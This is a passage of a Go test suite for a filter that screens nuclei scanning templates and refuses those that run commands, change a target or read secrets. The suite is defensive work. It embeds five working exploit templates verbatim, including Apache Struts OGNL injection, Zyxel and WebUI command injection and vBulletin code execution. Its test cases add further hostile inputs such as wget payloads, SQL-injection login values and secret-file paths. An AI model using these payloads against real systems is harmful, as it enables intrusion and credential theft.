package main

import (
	"fmt"
	"slices"
	"strings"
	"testing"
)

// Five of the 236 templates of nuclei-templates v10.5.4 (commit e7a2f7f0267c) that their authors tag as running a command and
// the screen passed before its second half: what the author says of each, its links and its long texts left out,
// and its requests and matchers byte for byte, but for the at signs of CVE-2018-11776, which the test puts in: a Java class between two
// of them reads as an email address to the repository's own scan. The first is a plain GET whose Content-Type header is the attack.
var runACommand = []struct{ name, head, http string }{
	{"CVE-2017-5638", `id: CVE-2017-5638
info:
  name: Apache Struts 2 - Remote Command Execution
  severity: critical
  classification:
    cwe-id: CWE-20
  tags: cve2017,cve,apache,kev,msf,struts,rce,vkev,vuln
`, `http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: %{(#test='multipart/form-data').(#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)).(#cmd='cat /etc/passwd').(#p=new java.lang.ProcessBuilder({'/bin/sh','-c',#cmd})).(#p.redirectErrorStream(true)).(#process=#p.start()).(#sc=new java.util.Scanner(#process.getInputStream())).(#sc.useDelimiter('ZZZZZZZZ')).(#rw=@org.apache.struts2.ServletActionContext@getResponse().getWriter()).(#rw.println(#sc.next())).(#rw.flush())}

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
`},
	{"CVE-2018-11776", `id: CVE-2018-11776
info:
  name: Apache Struts2 S2-057 - Remote Code Execution
  severity: high
  classification:
    cwe-id: CWE-20
  tags: cve,cve2018,packetstorm,apache,rce,struts,kev,vkev,vuln
`, strings.ReplaceAll(`http:
  - method: GET
    path:
      - "{{BaseURL}}/%24%7B%28%23_memberAccess%5B%27allowStaticMethodAccess%27%5D%3Dtrue%29.%28%23cmd%3D%27cat%20/etc/passwd%27%29.%28%23iswin%3D%28AT-SIGNjava.lang.SystemAT-SIGNgetProperty%28%27os.name%27%29.toLowerCase%28%29.contains%28%27win%27%29%29%29.%28%23cmds%3D%28%23iswin%3F%7B%27cmd.exe%27%2C%27/c%27%2C%23cmd%7D%3A%7B%27bash%27%2C%27-c%27%2C%23cmd%7D%29%29.%28%23p%3Dnew%20java.lang.ProcessBuilder%28%23cmds%29%29.%28%23p.redirectErrorStream%28true%29%29.%28%23process%3D%23p.start%28%29%29.%28%23ros%3D%28AT-SIGNorg.apache.struts2.ServletActionContextAT-SIGNgetResponse%28%29.getOutputStream%28%29%29%29.%28AT-SIGNorg.apache.commons.io.IOUtilsAT-SIGNcopy%28%23process.getInputStream%28%29%2C%23ros%29%29.%28%23ros.flush%28%29%29%7D/help.action"
      - "{{BaseURL}}/%24%7B%28%23dm%3DAT-SIGNognl.OgnlContextAT-SIGNDEFAULT_MEMBER_ACCESS%29.%28%23ct%3D%23request%5B%27struts.valueStack%27%5D.context%29.%28%23cr%3D%23ct%5B%27com.opensymphony.xwork2.ActionContext.container%27%5D%29.%28%23ou%3D%23cr.getInstance%28AT-SIGNcom.opensymphony.xwork2.ognl.OgnlUtilAT-SIGNclass%29%29.%28%23ou.getExcludedPackageNames%28%29.clear%28%29%29.%28%23ou.getExcludedClasses%28%29.clear%28%29%29.%28%23ct.setMemberAccess%28%23dm%29%29.%28%23a%3DAT-SIGNjava.lang.RuntimeAT-SIGNgetRuntime%28%29.exec%28%27cat%20/etc/passwd%27%29%29.%28AT-SIGNorg.apache.commons.io.IOUtilsAT-SIGNtoString%28%23a.getInputStream%28%29%29%29%7D/actionChain1.action"
      - "{{BaseURL}}/%24%7B%28%23_memberAccess%5B%22allowStaticMethodAccess%22%5D%3Dtrue%2C%23a%3DAT-SIGNjava.lang.RuntimeAT-SIGNgetRuntime%28%29.exec%28%27cat%20/etc/passwd%27%29.getInputStream%28%29%2C%23b%3Dnew%20java.io.InputStreamReader%28%23a%29%2C%23c%3Dnew%20%20java.io.BufferedReader%28%23b%29%2C%23d%3Dnew%20char%5B51020%5D%2C%23c.read%28%23d%29%2C%23sbtest%3DAT-SIGNorg.apache.struts2.ServletActionContextAT-SIGNgetResponse%28%29.getWriter%28%29%2C%23sbtest.println%28%23d%29%2C%23sbtest.close%28%29%29%7D/actionChain1.action"

    stop-at-first-match: true
    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200 || status_code == 302'
          - "regex('root:.*:0:0:', body) || regex('root:.*:0:0:', header)"
        condition: and
`, "AT-SIGN", "@")},
	{"CVE-2020-9054", `id: CVE-2020-9054
info:
  name: Zyxel NAS Firmware 5.21- Remote Code Execution
  severity: critical
  classification:
    cwe-id: CWE-78
  tags: cve2020,cve,rce,zyxel,injection,kev,vkev,vuln
`, `http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/weblogin.cgi?username=admin';cat /etc/passwd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
`},
	{"CVE-2019-16759", `id: CVE-2019-16759
info:
  name: vBulletin 5.0.0-5.5.4 - Remote Command Execution
  severity: critical
  classification:
    cwe-id: CWE-94
  tags: cve,cve2019,rce,kev,seclists,vbulletin,vkev,vuln
`, `http:
  - raw:
      - |
        POST /ajax/render/widget_tabbedcontainer_tab_panel HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        subWidgets[0][template]=widget_php&subWidgets[0][config][code]=echo%20md5%28%22CVE-2019-16759%22%29%3B

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "addcc9f9f2f40e2e6aca3079b73d9d17"

      - type: status
        status:
          - 200
`},
	{"webui-rce", `id: webui-rce
info:
  name: WebUI 1.5b6 - Remote Code Execution
  severity: critical
  classification:
    cwe-id: CWE-77
  tags: webui,rce,edb,vuln
`, `http:
  - method: GET
    path:
      - '{{BaseURL}}/mainfile.php?username=test&password=testpoc&_login=1&Logon=%27%3Becho%20md5(TestPoc)%3B%27'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "c5b3d7397a90f42d222f7ed9408c0dc6"
        part: body

      - type: status
        status:
          - 200
`},
}

// refusals is what the screen says of one template put in a set.
func refusals(t *testing.T, set, text string) []string {
	t.Helper()
	return problems(root(t, map[string]string{set + "/bad.yaml": text}))
}

// Failed before the second half: each passed in every set, the scan class detect set among them.
func TestATemplateThatRunsACommandIsRefusedInEverySet(t *testing.T) {
	for _, c := range runACommand {
		for _, set := range webSets {
			got := refusals(t, set, c.head+c.http)
			if len(got) == 0 || !strings.HasPrefix(got[0], set+"/bad.yaml: it runs a command on the target: ") ||
				!strings.HasSuffix(got[0], "; no set of this image holds one, and "+needs[runsCommand]) {
				t.Errorf("%s in %s: got %q", c.name, set, got)
			}
			// The same requests with nothing the author says of them: a tag may be missing, and the request still says it.
			got = refusals(t, set, "id: x\ninfo:\n  name: x\n  severity: info\n"+c.http)
			if len(got) == 0 || !strings.HasPrefix(got[0], set+"/bad.yaml: it runs a command on the target: its request holds ") {
				t.Errorf("%s in %s, its author's words gone: got %q", c.name, set, got)
			}
		}
	}
}

// one is a template of one request, with the author's words given.
func one(info, request string) string {
	return "id: x\ninfo:\n  name: x\n  severity: info\n" + info + "http:\n" + request
}

func TestWhatATemplateDoesIsReadFromItsRequestItsMatcherAndItsAuthor(t *testing.T) {
	const get = "  - method: GET\n    path:\n      - '{{BaseURL}}"
	const raw = "  - raw:\n      - |\n        "
	const host = "\n        Host: {{Hostname}}\n"
	const status = "    matchers:\n      - type: status\n        status: [200]\n"
	const passwd = "    matchers:\n      - type: regex\n        regex: ['root:.*:0:0:']\n"
	list := func(values string) string { return "    payloads:\n      p: [" + values + "]\n" }
	login := func(address, body, users, passwords string) string {
		return one("  tags: default-login\n", raw+"POST "+address+" HTTP/1.1"+host+"\n        "+body+"\n    attack: pitchfork\n    payloads:\n      u: ["+users+"]\n      p: ["+passwords+"]\n")
	}
	many := strings.TrimSuffix(strings.Repeat("a, ", 401), ", ")
	secret := "it takes a secret from the target: "
	command, change, unsure := "it runs a command on the target: ", "it changes something on the target: ", "the screen cannot tell what it does to the target, so it is refused: "
	cases := []struct{ name, text, want string }{
		// Its request changes something: by its method, by its address, or by a header that makes a GET another method.
		{"a POST", one("", raw+"POST /api/users HTTP/1.1"+host+"\n        a=b\n"), change + "its request's method is \"POST\""},
		{"a DELETE", one("", "  - method: DELETE\n    path:\n      - '{{BaseURL}}/api/users'\n"), change + "its request's method is \"DELETE\""},
		{"a GET that restarts a phone", one("", get+"/admin/SysToolReboot'\n"), change + "its request's address says \"reboot\""},
		{"a GET that deletes, its percent signs twice over", one("", get+"/admin/%2564elete'\n"), change + "its request's address says \"delete\""},
		{"wordpress-wp-cron's GET", one("", get+"/wp-cron.php'\n"), change + "its request's address says \"cron\""},
		{"a method in a header", one("", raw+"GET /api/users HTTP/1.1"+host+"        X-HTTP-Method-Override: DELETE\n"),
			change + "its request sends the header \"X-HTTP-Method-Override\", which can make a GET another method"},
		{"a tag that says it stops a service", one("  tags: cisco,dos\n", get+"/x'\n"), change + "its author's tag \"dos\""},
		{"a list of tags", one("  tags: [x, FileUpload]\n", get+"/x'\n"), change + "its author's tag \"FileUpload\""},
		// Its request runs a command: in its address, a header, its body or a payload.
		{"a command behind percent signs", one("", get+"/x?q=%2577hoami'\n"), command + "its request holds \"whoami\""},
		{"a command parameter", one("", get+"/x?cmd=1'\n"), command + "its request holds \"cmd\""},
		{"a program by its path", one("", get+"/cgi-bin/.%2e/.%2e/bin/id'\n"), command + "its request holds \"bin/i\""},
		{"a command in a payload", one("", get+"/{{p}}'\n    payloads:\n      p: ['a', ';wget x']\n"), command + "its request holds \"wget\""},
		{"an expression in a header", one("", raw+"GET / HTTP/1.1"+host+"        User-Agent: ${7*7}\n"), command + "its request holds \"${\""},
		{"two payloads that join", one("", get+"/{{a}}{{b}}'\n    payloads:\n      a: [who]\n      b: [ami]\n"), command + "its request holds \"{{\""},
		{"a payload joined to a word before it", one("", get+"/who{{p}}'\n    payloads:\n      p: [ami]\n"), command + "its request holds \"{{\""},
		{"a payload joined to a word after it", one("", get+"/{{p}}ami'\n    payloads:\n      p: [who]\n"), command + "its request holds \"{{\""},
		{"a weakness that runs code", one("  classification:\n    cwe-id: CWE-22,CWE-94\n", get+"/x'\n"), command + "its author files it under CWE-94"},
		{"a title", strings.Replace(one("", get+"/x'\n"), "name: x", "name: X - Remote Code Execution", 1), command + "its author's title says \"remote code\""},
		// What the screen cannot tell is refused, in words.
		{"a tag of a class with no set", one("  tags: x,sqli\n", get+"/x'\n"), unsure + "its author's tag \"sqli\""},
		{"an address with a quote", one("", get+"/x?id=1%27'\n"), unsure + "its request's address is not plain names and values"},
		{"an address with a line break", one("", get+"/x?k=a%0ab'\n"), unsure + "its request's address is not plain names and values"},
		{"an address nobody can undo", one("", get+"/x?k=%zz'\n"), unsure + "its request's address has percent signs that do not undone read as text"},
		{"a header with no place in a read", one("", raw+"GET / HTTP/1.1"+host+"        Cookie: a=b\n"), unsure + "its request sends the header \"Cookie\""},
		{"a header that is not plain", one("", raw+"GET / HTTP/1.1"+host+"        User-Agent: a'b\n"), unsure + "its request's header \"User-Agent\" is not plain text"},
		{"a header line folded", one("", raw+"GET / HTTP/1.1"+host+"        User-Agent: a\n         b\n"), unsure + "a raw request with a header line that is not a name and a value"},
		{"a GET with a body", one("", raw+"GET / HTTP/1.1"+host+"\n        a=b\n"), unsure + "a GET that sends a body"},
		{"a list to guess from", one("", get+"/{{p}}'\n    payloads:\n      p: ["+strings.TrimSuffix(strings.Repeat("a, ", 201), ", ")+"]\n"), unsure + "a request that tries values from a list"},
		{"an unsafe request", one("", raw+"GET / HTTP/1.1"+host+"    unsafe: true\n"), unsure + "an unsafe request, which nuclei sends as written"},
		{"a matcher that times the answer", one("", get+"/x'\n    matchers:\n      - type: dsl\n        dsl: ['duration>=6']\n"),
			unsure + "its matcher looks for \"duration>\", which only what a request ran, or a delay, would show"},
		{"a matcher for a command's words", one("", get+"/x'\n    matchers:\n      - type: regex\n        regex: ['uid=[0-9]+']\n"),
			unsure + "its matcher looks for \"uid\", which only what a request ran, or a delay, would show"},
		{"an address that asks for an action", one("", get+"/admin-ajax.php?a=b&action=test'\n"), unsure + "its request's address asks by the name \"action\", and only the server knows what it does then"},
		{"an address that asks another server", one("", get+"/fetch?url=x'\n"), unsure + "its request's address asks by the name \"url\", and only the server knows what it does then"},
		{"an address with an empty step", one("", get+"/.//a'\n"), unsure + "its request's address is not plain names and values"},
		{"a server's private folder", one("", get+"/WEB-INF/web.xml'\n"), unsure + "it speaks of a file on the server, and its request and its matcher do not both name a system file the screen knows"},
		// The author's word alone lets nothing in: a file's proof with no file named, a file named with no proof, a sign-in that is none.
		{"a proof with no file named", one("  tags: lfi\n", get+"/x?f=a'\n"+passwd), unsure + "it speaks of a file on the server, and its request and its matcher do not both name a system file the screen knows"},
		{"a file named with no proof", one("  tags: lfi\n", get+"/x?f=/etc/passwd'\n"+status), unsure + "it speaks of a file on the server, and its request and its matcher do not both name a system file the screen knows"},
		{"a file the screen does not know", one("  tags: lfi\n", get+"/x?f=../../app/db.yml'\n"+status), unsure + "it speaks of a file on the server, and its request and its matcher do not both name a system file the screen knows"},
		{"a sign-in tag on a GET", one("  tags: default-login\n", get+"/login'\n"), unsure + "its author's words say it signs in, and its request is no sign-in the screen knows"},
		{"a sign-in tag on another address", one("  tags: default-login\n", raw+"POST /api/users HTTP/1.1"+host+"\n        u={{u}}&p={{p}}\n    payloads:\n      u: [a]\n      p: [b]\n"),
			unsure + "its author's words say it signs in, and its address is no plain sign-in address"},
		// A page that includes what it is given would run another host's file.
		{"a file of a third host", one("", get+"/x?page=http://third.example/etc/passwd'\n"+passwd), unsure + "it reads a file by the scheme \"http:\", which may ask another server or run what it reads"},
		{"a file by a filter", one("", get+"/x?page=php://filter/resource=/etc/passwd'\n"+passwd), unsure + "it reads a file by the scheme \"php:\", which may ask another server or run what it reads"},
		{"a file of a third host with no scheme", one("", get+"/x?page=//third.example/etc/passwd'\n"+passwd), unsure + "it reads a file from \"third.example\", which reads as another host"},
		{"a file of a host with a short name", one("", get+"/x?page=//files/etc/passwd'\n"+passwd), unsure + "it reads a file from \"files\", which reads as another host"},
		{"a file of a third host's share", one("", get+"/x?page=%5c%5cthird.example%5cwindows%5cwin.ini'\n"+passwd), unsure + "it reads a file from \"third.example\", which reads as another host"},
		{"a file of a third host behind file:", one("", get+"/x?page=file://third.example/etc/passwd'\n"+passwd), unsure + "it reads a file from \"third.example\", which reads as another host"},
		// the file it names, and no other.
		{"a key beside the file", one("", get+"/x?f=/root/.ssh/id_rsa&y=/etc/passwd'\n"+passwd), secret + "its request's address says \".ssh\""},
		{"another file beside it", one("", get+"/x?f=/var/www/app.php&y=/etc/passwd'\n"+passwd), unsure + "it names a system file, and another path of the server beside it: \"var\""},
		{"another path before the file", one("", get+"/a/../b?y=/etc/passwd'\n"+passwd), unsure + "it names a system file, and another path of the server beside it: \"..\""},
		{"a file it climbs on from", one("", get+"/x?f=/etc/passwd/../shadow'\n"+passwd), unsure + "it names a system file and goes on past it"},
		{"a bare query beside the file", one("", get+"/etc/passwd?-s'\n"+passwd), unsure + "its request's address has the bare query \"-s\", which an old web program reads as its command line"},
		{"an action beside the file", one("", get+"/x?do=wipe&y=/etc/passwd'\n"+passwd), change + "its request's address says \"wipe\""},
		{"a file through a third host's path", one("", get+"/proxy//third.example/etc/passwd'\n"+passwd), unsure + "it reads a file from \"third.example\", which reads as another host"},
		{"another host beside the file", one("", get+"/x?u=192.0.2.7&y=/etc/passwd'\n"+passwd), unsure + "its request's address hands over \"192.0.2.7\", which reads as another host"},
		// a reader's list, each value in its place.
		{"a value that changes something", one("", get+"/{{p}}?f=/etc/passwd'\n"+list("a, admin/delete-all")+passwd), change + "its request's address says \"delete\", with \"admin/delete-all\" from its list"},
		{"a value that names a key", one("", get+"/x?f=/etc/passwd&z={{p}}'\n"+list("/root/.ssh/id_rsa")+passwd), secret + "its request's address says \".ssh\", with \"root/.ssh/id_rsa\" from its list"},
		{"a value that names another host", one("", get+"/x?f=/etc/passwd&z={{p}}'\n"+list("third.example")+passwd), unsure + "its request's address hands over \"third.example\", which reads as another host, with \"third.example\" from its list"},
		{"a value in a header", one("", raw+"GET /x?f=/etc/passwd HTTP/1.1"+host+"        Referer: {{p}}\n"+list("\"a'b\"")+passwd), unsure + "its request's header \"Referer\" is not plain text, with \"a'b\" from its list"},
		{"a long list beside a file", one("", get+"/{{p}}?f=/etc/passwd'\n"+list(many)+passwd), unsure + "it asks for a file with 401 values of a list, over the 400 a set may"},
		{"two lists beside a file", one("", get+"/{{p}}/{{q}}?f=/etc/passwd'\n"+list("a")+"      q: [b]\n"+passwd), unsure + "a file's address with values from more than one list"},
		// a sign-in, and not the making of a user or a new password.
		{"a word that ends in one", login("/newlogin", "name={{u}}&password={{p}}", "a", "b"), unsure + "its author's words say it signs in, and its address is no plain sign-in address"},
		{"a user made", login("/api/auth/users", "name={{u}}&password={{p}}", "a", "b"), unsure + "its author's words say it signs in, and its address is no plain sign-in address"},
		{"an address with a word in it", login("/authors", "name={{u}}&password={{p}}", "a", "b"), unsure + "its author's words say it signs in, and its address is no plain sign-in address"},
		{"fields that are no user and password", login("/auth", "old={{u}}&new={{p}}", "a", "b"), unsure + "its author's words say it signs in, and its two fields, \"old\" and \"new\", are not a user's name and a password by name"},
		{"a new password", login("/login", "user={{u}}&newpassword={{p}}", "a", "b"), unsure + "its author's words say it signs in, and its two fields, \"user\" and \"newpassword\", are not a user's name and a password by name"},
		// what it types, and how often.
		{"a user name that ends a text", login("/login", "user={{u}}&password={{p}}", "\"admin' --\"", "b"), unsure + "its author's words say it signs in, and it types \"admin' --\", which is no plain name or password"},
		{"a value that adds a field", login("/login", "user={{u}}&password={{p}}", "admin&role=admin", "b"), unsure + "its author's words say it signs in, and it types \"admin&role=admin\", which is no plain name or password"},
		{"seventeen pairs", login("/login", "user={{u}}&password={{p}}", "a", "1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13, 14, 15, 16, 17"), unsure + "it tries 17 pairs of a user name and a password, over the 16 a sign-in may, and more would lock accounts"},
		{"every name with every password", strings.Replace(login("/login", "user={{u}}&password={{p}}", "a, b, c, d", "1, 2, 3, 4, 5"), "pitchfork", "clusterbomb", 1), unsure + "it tries 20 pairs of a user name and a password"},
		// an action word joined to another, and a query that is a command line.
		{"a joined word", one("", get+"/deleteuser'\n"), change + "its request's address says \"delete\""},
		{"a word a capital does not split", one("", get+"/DBReset'\n"), change + "its request's address says \"reset\""},
		{"a word with a number", one("", get+"/reboot2'\n"), change + "its request's address says \"reboot\""},
		{"a word of its own", one("", get+"/cgi/poweroff'\n"), change + "its request's address says \"poweroff\""},
		{"a bare query", one("", get+"/shell?id'\n"), unsure + "its request's address has the bare query \"id\", which an old web program reads as its command line"},
		{"a bare query with a dash", one("", get+"/index.php?-s'\n"), unsure + "its request's address has the bare query \"-s\", which an old web program reads as its command line"},
		{"an installer asked with a query", one("", get+"/install?step=2'\n"), change + "its request's address says \"install\""},
		{"an installer with a second action word", one("", get+"/setup/run'\n"), change + "its request's address says \"run\""},
		{"two soft words", one("", get+"/setup/init.php'\n"), change + "its request's address says \"init\""},
		// a secret, by its address, its matcher, its extractor, its tag and its title.
		{"an environment file", one("", get+"/.env'\n"), secret + "its request's address says \".env\""},
		{"a password file", one("", get+"/.htpasswd'\n"), secret + "its request's address says \"passw\""},
		{"a private key", one("", get+"/storage/oauth-private.key'\n"), secret + "its request's address says \"private.key\""},
		{"a list of client secrets", one("", get+"/client_secrets.json'\n"), secret + "its request's address says \"secret\""},
		{"an exported configuration", one("", get+"/cgi-bin/exportCfgwithpasswd'\n"), secret + "its request's address says \"exportcfg\""},
		{"a copy of a database", one("", get+"/backup.sql'\n"), secret + "its request's address says \".sql\""},
		{"a matcher for a password's value", one("", get+"/x'\n    matchers:\n      - type: word\n        words: ['DB_PASSWORD=']\n"), secret + "its matcher looks for the value of \"password\""},
		{"a matcher for a private key", one("", get+"/x'\n    matchers:\n      - type: word\n        words: ['-----BEGIN RSA PRIVATE KEY-----']\n"), secret + "its matcher looks for the value of \"begin rsa private key\""},
		{"an extractor that takes a token", one("", get+"/x'\n    extractors:\n      - type: regex\n        regex: ['access_token.([a-z]+)']\n"), secret + "its extractor takes \"access_token\""},
		{"a tag that says a token", one("  tags: exposure,token\n", get+"/x'\n"), secret + "its author's tag \"token\""},
		{"a title that says a password", strings.Replace(one("", get+"/x'\n"), "name: x", "name: X - Password Disclosure", 1), secret + "its author's title says \"password disclosure\""},
		// The home page holds no secret; a page of its own beside it is not the home page.
		{"a home page and a page of its own", one("  tags: token\n", get+"/'\n      - '{{BaseURL}}/x'\n"), secret + "its author's tag \"token\""},
		{"a home page asked with a query", one("  tags: token\n", get+"/?a=b'\n"), secret + "its author's tag \"token\""},
		{"a page beside an open one", one("", get+"/.ssh/id_rsa'\n"), secret + "its request's address says \".ssh\""},
		{"an open page's name further down", one("", get+"/a/.ssh/known_hosts'\n"), secret + "its request's address says \".ssh\""},
		// Four hard words beside a system file, and a host written as one number.
		{"a file removed", one("", get+"/x?action=rm&file=/etc/passwd'\n"+passwd), change + "its request's address says \"rm\""},
		{"a file moved", one("", get+"/x?action=mv&file=/etc/passwd'\n"+passwd), change + "its request's address says \"mv\""},
		{"a file's mode changed", one("", get+"/x?action=chmod&file=/etc/passwd'\n"+passwd), change + "its request's address says \"chmod\""},
		{"a file's owner changed", one("", get+"/x?action=chown&file=/etc/passwd'\n"+passwd), change + "its request's address says \"chown\""},
		{"a host as one number", one("", get+"/x?u=2130706433'\n"), unsure + "its request's address hands over \"2130706433\", which reads as another host"},
		{"a host as a hexadecimal number", one("", get+"/x?u=0x7f000001'\n"), unsure + "its request's address hands over \"0x7f000001\", which reads as another host"},
		{"a host as an octal number", one("", get+"/x?u=017700000001'\n"), unsure + "its request's address hands over \"017700000001\", which reads as another host"},
		{"a host as one number beside a file", one("", get+"/x?u=2130706433&f=/etc/passwd'\n"+passwd), unsure + "its request's address hands over \"2130706433\", which reads as another host"},
		{"a line of spaces that ends the headers", one("", "  - raw: [\"GET /x HTTP/1.1\\nHost: {{Hostname}}\\n \\na=b\"]\n"), unsure + "a GET that sends a body"},
		{"a matcher in another writing", one("", get+"/x'\n    matchers:\n      - type: word\n        encoding: hex\n        words: ['7569643d']\n"), unsure + "its matcher's words are encoded"},
		{"a matcher in pieces", one("", get+"/x'\n    matchers:\n      - type: dsl\n        dsl: ['contains(body, \"ui\" + \"d=\")']\n"), unsure + "its matcher puts its words together from pieces"},
		{"an address handed over", one("", get+"/x?u=192.0.2.7'\n"), unsure + "its request's address hands over \"192.0.2.7\", which reads as another host"},
		{"a host as a step", one("", get+"/proxy/third.example/x'\n"), unsure + "its request's address hands over \"third.example\", which reads as another host"},
		{"a sign-in that sends more", one("  tags: default-login\n", raw+"POST /login HTTP/1.1"+host+"\n        u={{u}}&p={{p}}&role=admin\n    payloads:\n      u: [a]\n      p: [b]\n"),
			unsure + "its author's words say it signs in, and its body is not one user name and one password of its own lists"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			for _, set := range webSets {
				got := refusals(t, set, c.text)
				if len(got) == 0 || !slices.ContainsFunc(got[:min(len(got), 2)], func(line string) bool { return strings.HasPrefix(line, set+"/bad.yaml: "+c.want) }) {
					t.Errorf("%s: want %q, got %q", set, c.want, got)
				}
			}
		})
	}
}

// Honest looks, sign-ins and reads, each of a shape the pinned release holds: the rules above cost none of them, and
// a page whose own name is install, setup, debug, start, backup or init comes back. Failed before: the six pages.
func TestALookPassesAndASignInOrAFileReadIsNamedAndRefused(t *testing.T) {
	const get = "  - method: GET\n    path:\n      - '{{BaseURL}}"
	const passwd = "    matchers:\n      - type: regex\n        regex: ['root:.*:0:0:']\n"
	login := func(address, body, users, passwords string) string {
		return one("  tags: default-login\n", "  - raw:\n      - |\n        POST "+address+" HTTP/1.1\n        Host: {{Hostname}}\n\n        "+body+
			"\n    attack: clusterbomb\n    payloads:\n      u: ["+users+"]\n      p: ["+passwords+"]\n")
	}
	cases := []struct{ name, does, text string }{
		{"an installer", "looks", one("", get+"/install/'\n")}, {"a setup page", "looks", one("", get+"/setup.php'\n")},
		{"an installer's page", "looks", one("", get+"/installer/install.php'\n")},
		{"a debug page", "looks", one("", get+"/debug/vars'\n")}, {"a start page", "looks", one("", get+"/start.html'\n")},
		{"a backup page", "looks", one("", get+"/backup/'\n")}, {"an init page", "looks", one("", get+"/init.js'\n")},
		{"a known bare query", "looks", one("", get+"/service?wsdl'\n")}, {"a step with a dot", "looks", one("", get+"/index.php/login'\n")},
		{"a page with a password field", "looks", one("", get+"/login'\n    matchers:\n      - type: word\n        words: ['type=\"password\"', 'Forgot password']\n")},
		{"a key in the home page", "looks", strings.Replace(one("  tags: exposure,token\n", get+"'\n    extractors:\n      - type: regex\n        regex: ['access_token=([a-z]+)']\n"), "name: x", "name: X API Key - Exposure", 1)},
		{"a key in the home page by its matcher", "looks", one("  tags: tokens\n", get+"/'\n    matchers:\n      - type: regex\n        regex: ['api_key=[a-z]+']\n")},
		{"public keys", "looks", one("  tags: exposure,token\n", get+"/.well-known/jwks.json'\n      - '{{BaseURL}}/.well-known/openid-configuration/jwks'\n      - '{{BaseURL}}/jwks'\n")},
		{"public keys of a server", "looks", one("", get+"/.ssh/known_hosts.old'\n      - '{{BaseURL}}/_/.ssh/authorized_keys'\n      - '{{BaseURL}}/.authorized_keys'\n")},
		{"the other open pages", "looks", one("", get+"/Thumbs.db'\n      - '{{BaseURL}}/arcgis/tokens/'\n      - '{{BaseURL}}/password-page/ovf/account-credentials-ovf'\n      - '{{BaseURL}}/.settings/rules.json?auth=FIREBASE_SECRET'\n")},
		{"a sign-in page and a list of users", "looks", one("", get+"/login.cs'\n      - '{{BaseURL}}/backend/admin/users?username=anonymous'\n    matchers:\n      - type: word\n        words: ['Password:', '\"newPassword\":\"\"']\n")},
		{"a number that is no host", "looks", one("", get+"/x?id=1234567&n=2147483647'\n")},
		{"a sign-in whose answer is looked through", "signs in", strings.Replace(login("/api/login", "user={{u}}&password={{p}}", "admin", "admin"), "    attack", "    extractors:\n      - type: json\n        json: ['.accessToken']\n    attack", 1)},
		{"a tab before the request line", "looks", one("", "  - raw: [\"\\t\\nGET /version HTTP/1.1\\nHost: {{Hostname}}\\n\"]\n")},
		{"a file by file:", "reads a file", one("", get+"/x?f=file:///etc/passwd'\n"+passwd)}, {"a file on a drive", "reads a file", one("", get+"/x?f=c:/windows/win.ini'\n"+strings.Replace(passwd, "root:.*:0:0:", "bit app support", 1))},
		{"a file by its climb", "reads a file", one("", get+"/a/..%2f..%2f..%2fetc%2fpasswd'\n"+passwd)}, {"a file with doubled marks", "reads a file", one("", get+"/x?f=....//....//etc/passwd'\n"+passwd)},
		{"a file asked with a task", "reads a file", one("", get+"/x.php?task=get&passw=&f=../../etc/passwd&as=passwd'\n"+passwd)},
		{"a file with more behind a number sign", "reads a file", one("", get+"/a/..%2f..%2fetc%2fpasswd%23foo/development'\n"+passwd)},
		{"a file with a page's path behind it", "reads a file", one("", get+"/a/../b/../../etc/passwd?/a/b/'\n"+passwd)},
		{"a file under plain names", "reads a file", one("", get+"/{{p}}/../../etc/passwd'\n    payloads:\n      p: [graph, table-old]\n"+passwd)},
		{"a sign-in checked", "signs in", login("/login/verify", "username={{u}}&password={{p}}", "admin", "123")},
		{"a sign-in by JSON", "signs in", login("/api/v1/user/login", "{\"userName\":\"{{u}}\",\"password\":\"{{p}}\"}", "dev@lab.example", "db/wp.no1")},
		{"a sign-in that answers with a token", "signs in", strings.Replace(login("/api/authenticate", "email={{u}}&password={{p}}", "admin", "admin"), "    attack", "    matchers:\n      - type: word\n        words: ['\"auth_token\":']\n    attack", 1)},
		{"sixteen pairs", "signs in", login("/_session", "name={{u}}&password={{p}}", "a, b, c, d", "1, 2, 3, 4")},
	}
	for _, c := range cases {
		got := refusals(t, "detect", c.text)
		if c.does == "looks" {
			if len(got) != 0 {
				t.Errorf("%s: got %q", c.name, got)
			}
			continue
		}
		// One that signs in or reads a file is known for what it does, and refused by that name alone: no set here is approved for it.
		if len(got) != 1 || !strings.HasPrefix(got[0], "detect/bad.yaml: it "+c.does+": ") || !strings.HasSuffix(got[0], "; the detect set holds templates that look alone") {
			t.Errorf("%s: want it named as one that %s, got %q", c.name, c.does, got)
		}
	}
}

// An open page is a whole address: one letter more after it, or a folder before it, is another page, and what is said of that
// one counts. The rule was right before; no test saw it broken (a mutation that left one page open at its end).
func TestAnOpenPageIsAWholeAddress(t *testing.T) {
	pages := []string{"/", "/jwks", "/jwks.json", "/.well-known/jwks", "/.well-known/openid-configuration/jwks.json", "/.ssh/authorized_keys", "/_/.ssh/authorized_keys",
		"/.ssh/known_hosts", "/.ssh/known_hosts.old", "/authorized_keys", "/.authorized_keys", "/thumbs.db", "/arcgis/tokens/", "/password-page/ovf/account-credentials-ovf",
		"/.settings/rules.json?auth=firebase_secret", "/login.cs", "/backend/admin/users?username=anonymous"}
	for _, page := range pages {
		if !openPages.MatchString(page) {
			t.Errorf("%s is no open page", page)
		}
		for _, other := range []string{page + "x", page + "/x", "/a" + page, "/a/.." + page} {
			if openPages.MatchString(other) {
				t.Errorf("%s is an open page", other)
			}
			text := "id: x\ninfo:\n  name: x\n  severity: info\n  tags: token\nhttp:\n  - method: GET\n    path: ['{{BaseURL}}" + other + "']\n"
